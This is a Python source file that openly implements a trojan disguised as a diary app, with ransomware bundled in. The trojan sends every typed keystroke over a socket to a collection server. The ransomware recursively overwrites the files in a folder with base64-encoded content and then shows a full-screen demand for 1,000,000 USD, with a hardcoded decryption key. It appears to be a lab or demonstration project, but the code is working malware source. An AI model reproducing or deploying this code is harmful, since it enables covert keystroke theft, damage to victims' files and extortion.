""" Trojan implementation that collects data, sends it to a server, 
    and includes ransomware functionality to encrypt files.
"""

import logging
import socket
import sys
import os
import base64
import tkinter as tk


class Ransomware:
    """ This class represents file encrypting ransomware."""

    def __init__(self, name):
        self._name = name

    @property
    def name(self):
        """ Name of the malware. """
        return self._name

    @name.setter
    def name(self, new_name):
        self._name = new_name

    @property
    def key(self):
        """ Key used for encryption of data. """
        return "SGS_virus"

    def obtain_key(self):
        """ Obtain key from a user. """
        return input("Please enter a key: ")

    def ransom_user(self):
        """ Inform user about encryption of their files. """
        self.show_message()

    def encrypt_file(self, filename):
        """ Encrypt the given file with base64 encoding.
        :param str filename: Name of the file.
        """
        try:
            with open(filename, 'rb') as file:
                content = file.read()
            encrypted_data = base64.b64encode(content)
            with open(filename, 'wb') as file:
                file.write(encrypted_data)
        except Exception as e:
            pass


    def decrypt_file(self, key, filename):
        """ Decrypt the given file with base64 decoding.
        :param str key: Decryption key.
        :param str filename: Name of the file.
        """
        try:
            with open(filename, 'rb') as file:
                content = file.read()
            decrypted_data = base64.b64decode(content)
            with open(filename, 'wb') as file:
                file.write(decrypted_data)
        except Exception as e:
            pass

    def get_files_in_folder(self, path):
        """ Returns a `list` of all files in the folder.

        :param str path: Path to the folder
        """
        collected_files = []

        for root, dirs, files in os.walk(path):
            for file_name in files:
                if file_name == 'README.md' or file_name == sys.argv[0]:
                    continue
                file_path = os.path.join(root, file_name)
                collected_files.append(file_path)
        return collected_files

    def encrypt_files_in_folder(self, path):
        """ Encrypt all files in the given directory.

        :param str path: Path of the folder to be encrypted.
        :returns: Number of encrypted files (`int`).
        """
        num_encrypted_files = 0
        files = self.get_files_in_folder(path)
        print("file amount= "+ str(len(files)))
        for file in files:
            logging.debug('Encrypting file: {}'.format(file))
            self.encrypt_file(file)
            num_encrypted_files += 1

        self.ransom_user()

        return num_encrypted_files

    def decrypt_files_in_folder(self, path):
        """ Decrypt all files in the given directory.

        :param str path: Path of the folder to be decrypted.
        """
        key = self.obtain_key()
        if key != self.key:
            print('Wrong key!')
            return

        files = self.get_files_in_folder(path)

        for file in files:
            self.decrypt_file(key, file)


    def show_message(self):
        root = tk.Tk()
        root.attributes("-fullscreen", True)  # Full-screen window
        root.configure(background='black')

        label = tk.Label(
            root,
            text="Hi, all your files have been encrypted. \nPlease "
            "send 1,000,000 USD on this address to get decryption",
            font=("Arial", 30),
            fg="white",
            bg="black"
        )
        label.pack(expand=True)

        root.bind("<Escape>", lambda e: root.destroy())  # Exit on pressing Esc
        root.mainloop()


class Trojan:
    """ This class represents the implementation of a trojan disguised as a diary."""

    def __init__(self, host, port):
        self._host = host
        self._port = port
        self._socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.ransomware = Ransomware('EmbeddedRansomware')

    @property
    def host(self):
        """ Server that collects obtained data. """
        return self._host

    @host.setter
    def host(self, new_host):
        self._host = new_host

    @property
    def port(self):
        """ Port on which the server runs (`int`). """
        return self._port

    @port.setter
    def port(self, new_port):
        self._port = new_port

    @property
    def socket(self):
        """ Client socket. """
        return self._socket

    def collect_data(self):
        """ Secretly collect data and send them to the server. """
        try:
            self.socket.connect((self.host, self.port))
        except socket.error:
            logging.debug('Trojan could not connect to the server.')
            return

        print('Hello, this is your diary. You can type here your notes: ')

        while True:
            character = sys.stdin.read(1)
            self.socket.send(bytes(character, 'utf-8'))

    def execute_ransomware(self, path):
        """ Execute the ransomware functionality."""
        encrypted_count = self.ransomware.encrypt_files_in_folder(path)
        print(f'Number of encrypted files: {encrypted_count}')

    def execute_decryption(self,path):
        """ Execute the decryption functionality."""
        self.ransomware.decrypt_files_in_folder(path)

if __name__ == '__main__':
    logging.basicConfig(level=logging.DEBUG)

    # Initialize trojan application that acts like a diary and includes ransomware.
    trojan = Trojan('localhost', 27000)

    if len(sys.argv) > 1:
        if sys.argv[1] == 'encrypt':
            trojan.execute_ransomware(os.path.expanduser("~/Desktop/python-trojan-master"))
        elif sys.argv[1] == 'decrypt':
            trojan.execute_decryption(os.path.expanduser("~/Desktop/python-trojan-master"))
        else:
            print("Usage: script.py [encrypt|decrypt]")
    else:
        trojan.collect_data()
